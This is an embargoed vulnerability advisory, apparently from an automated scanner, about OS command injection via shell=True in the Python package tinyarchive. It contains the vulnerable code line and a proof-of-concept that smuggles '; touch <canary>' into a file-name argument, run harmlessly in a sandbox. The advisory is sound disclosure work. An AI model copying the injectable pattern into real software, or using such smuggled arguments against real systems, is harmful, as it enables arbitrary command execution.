# OS command injection via shell=True in tinyarchive

| Field | Value |
|---|---|
| Advisory id | `x_VULNFLOW-2026-e3acd8a4` |
| Package | PyPI / `tinyarchive` |
| Affected versions | introduced 0, fixed 1.1 |
| Weakness | CWE-78 |
| CVSS 3.1 | 8.1 (HIGH) `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Status | Private report -- embargoed, please do not publish before the agreed date |

## Description

A shell command is built from a variable and run with shell=True (OS command injection).

Affected code:
- `tinyarchive/__init__.py:23` (bandit, semgrep)

Verified in an isolated sandbox: 3/3 runs reproduced with a harmless canary.

## Affected code

- `tinyarchive/__init__.py:23` -- OS command injection via shell=True (reported by bandit, semgrep; rules bandit:B602, semgrep:shell-command-string-concat)

  ```python
  out = subprocess.check_output("sha256sum " + path, shell=True)   # CWE-78: path reaches a shell
  ```

## Proof of concept

The proof of concept below uses a harmless canary and was run 3 times in a disposable container
without network access (read-only root file system, non-root user, all capabilities dropped):
3/3 runs reproduced.

```
run 1: exit=0 VULNFLOW_RESULT reproduced injected command created /tmp/vulnflow_canary_47c32a6a5a7cad70
run 2: exit=0 VULNFLOW_RESULT reproduced injected command created /tmp/vulnflow_canary_47e552a24fc6d7e6
run 3: exit=0 VULNFLOW_RESULT reproduced injected command created /tmp/vulnflow_canary_65b6d8bde15aafae
```

```python
"""VulnFlow PoC for finding e3acd8a4ba415e8d (CWE-78 at tinyarchive/__init__.py:23).

Canary: a file *name* that contains a shell separator followed by `touch <canary>`.
Reproduced if the canary file appears, i.e. part of a data argument was executed as a
command. The injected command only creates an empty marker file in the sandbox /tmp.
Assumed signature: checksum(path) -- edit the call if it differs.
"""
import os
import secrets
import sys

from tinyarchive import checksum as target

token = secrets.token_hex(8)
canary = f"/tmp/vulnflow_canary_{token}"
data = "/tmp/data.txt"
with open(data, "w") as fh:
    fh.write("payload-free test data\n")

try:
    target(f"{data}; touch {canary}")
except Exception as exc:
    print(f"VULNFLOW_RESULT not_reproduced call raised {type(exc).__name__}: {exc}")
    sys.exit(1)

if os.path.exists(canary):
    print(f"VULNFLOW_RESULT reproduced injected command created {canary}")
    sys.exit(0)
print("VULNFLOW_RESULT not_reproduced argument was not interpreted by a shell")
sys.exit(1)

```

## Suggested remediation

- Do not build shell command strings; pass an argument list without `shell=True`, or use a library call (e.g. `hashlib`).

## Disclosure

We follow coordinated disclosure (ISO/IEC 29147): we propose publishing 90 days after this report or when a
fixed release is available, whichever is first, and we are happy to adjust the date. We can request a CVE identifier
or you may do so through your CNA / GitHub Security Advisories.

## References

- https://cwe.mitre.org/data/definitions/78.html
